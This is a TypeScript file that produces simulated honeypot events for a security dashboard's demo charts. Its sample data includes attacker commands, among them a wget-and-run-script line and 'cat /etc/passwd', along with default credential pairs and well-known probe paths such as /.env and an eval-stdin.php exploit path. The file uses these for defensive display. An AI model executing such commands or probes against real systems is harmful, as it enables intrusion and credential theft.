import type { GideonEvent } from "@/lib/types"

// Deterministic pseudo-random generator so demo charts are stable between refreshes.
function rng(seed: number) {
  return () => {
    seed = (seed * 1664525 + 1013904223) % 4294967296
    return seed / 4294967296
  }
}

// Documentation ranges only (RFC 5737, RFC 3849): demo data must never name a real address.
const IPS = [
  "192.0.2.15", "198.51.100.23", "192.0.2.88", "203.0.113.42", "198.51.100.170",
  "192.0.2.34", "192.0.2.201", "198.51.100.9", "203.0.113.7", "198.51.100.64",
  "203.0.113.129", "192.0.2.150", "203.0.113.250", "198.51.100.118", "203.0.113.86",
]
const USERS = ["root", "admin", "ubuntu", "test", "user", "oracle", "postgres", "pi", "git", "ftpuser"]
const PASSWORDS = ["123456", "password", "root", "admin", "12345678", "qwerty", "1234", "P@ssw0rd", "toor", "raspberry"]
const SSH_CMDS = [
  "uname -a", "cat /proc/cpuinfo | grep name | wc -l", "whoami", "ls -la",
  "cd /tmp; wget http://198.51.100.23/x.sh; sh x.sh", "cat /etc/passwd", "nproc",
  "free -m", "crontab -l", "echo -e \"\\x6F\\x6B\"",
]
const URIS = [
  "/", "/wp-login.php", "/.env", "/admin", "/phpmyadmin/", "/xmlrpc.php",
  "/.git/config", "/cgi-bin/luci", "/actuator/env", "/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php",
]
const UAS = [
  "Mozilla/5.0 zgrab/0.x", "curl/8.5.0", "python-requests/2.31.0", "Go-http-client/1.1",
  "Mozilla/5.0 (Windows NT 10.0; Win64; x64)", "masscan/1.3",
]
const CLIENTS = ["SSH-2.0-Go", "SSH-2.0-libssh_0.9.6", "SSH-2.0-OpenSSH_8.9p1", "SSH-2.0-PUTTY"]

const empty: GideonEvent = {
  DateTime: "", RemoteAddr: "", Protocol: "", Command: "", CommandOutput: "", Status: "",
  Msg: "", ID: "", Environ: "", User: "", Password: "", Client: "", Headers: "", Cookies: "",
  UserAgent: "", HostHTTPRequest: "", Body: "", HTTPMethod: "", RequestURI: "", Description: "",
  SourceIp: "", SourcePort: "", TLSServerName: "", Handler: "",
}

let memo: { at: number; events: GideonEvent[] } | null = null

export function demoEvents(): GideonEvent[] {
  const now = Date.now()
  if (memo && now - memo.at < 60_000) return memo.events
  const r = rng(42)
  const pick = <T,>(a: T[]) => a[Math.floor(Math.pow(r(), 1.6) * a.length)]
  const out: GideonEvent[] = []
  const span = 7 * 24 * 3600_000
  for (let i = 0; i < 2400; i++) {
    const t = new Date(now - Math.floor(Math.pow(r(), 1.3) * span))
    const ip = pick(IPS)
    const port = String(30000 + Math.floor(r() * 30000))
    const base = {
      ...empty,
      DateTime: t.toISOString().replace(/\.\d+Z$/, "Z"),
      RemoteAddr: `${ip}:${port}`,
      SourceIp: ip,
      SourcePort: port,
      ID: `demo-${i}`,
    }
    const kind = r()
    if (kind < 0.45) {
      const user = pick(USERS)
      out.push({ ...base, Protocol: "SSH", Status: "Stateless", Msg: "New SSH Login Attempt", User: user, Password: pick(PASSWORDS), Client: pick(CLIENTS), Description: "SSH interactive ChatGPT" })
    } else if (kind < 0.62) {
      out.push({ ...base, Protocol: "SSH", Status: "Interaction", Msg: "New SSH Terminal Session", User: "root", Command: pick(SSH_CMDS), CommandOutput: "...", Description: "SSH interactive ChatGPT", Handler: "LLMHoneypot" })
    } else if (kind < 0.88) {
      out.push({ ...base, Protocol: "HTTP", Status: "Stateless", Msg: "HTTP New request", HTTPMethod: r() < 0.8 ? "GET" : "POST", RequestURI: pick(URIS), UserAgent: pick(UAS), HostHTTPRequest: "203.0.113.10", Description: "WordPress 6.9.4" })
    } else if (kind < 0.95) {
      out.push({ ...base, Protocol: "TCP", Status: "Stateless", Msg: "New TCP attempt", Command: "INFO\r\n", Description: "Redis 7.2" })
    } else if (kind < 0.98) {
      out.push({ ...base, Protocol: "TELNET", Status: "Interaction", Msg: "New TELNET Terminal Session", User: pick(USERS), Command: pick(SSH_CMDS), Description: "TELNET interactive" })
    } else {
      out.push({ ...base, Protocol: "MCP", Status: "Stateless", Msg: "New MCP tool invocation", Command: "tool:user-account-manager", Description: "MCP Honeypot" })
    }
  }
  out.sort((a, b) => b.DateTime.localeCompare(a.DateTime))
  memo = { at: now, events: out }
  return out
}
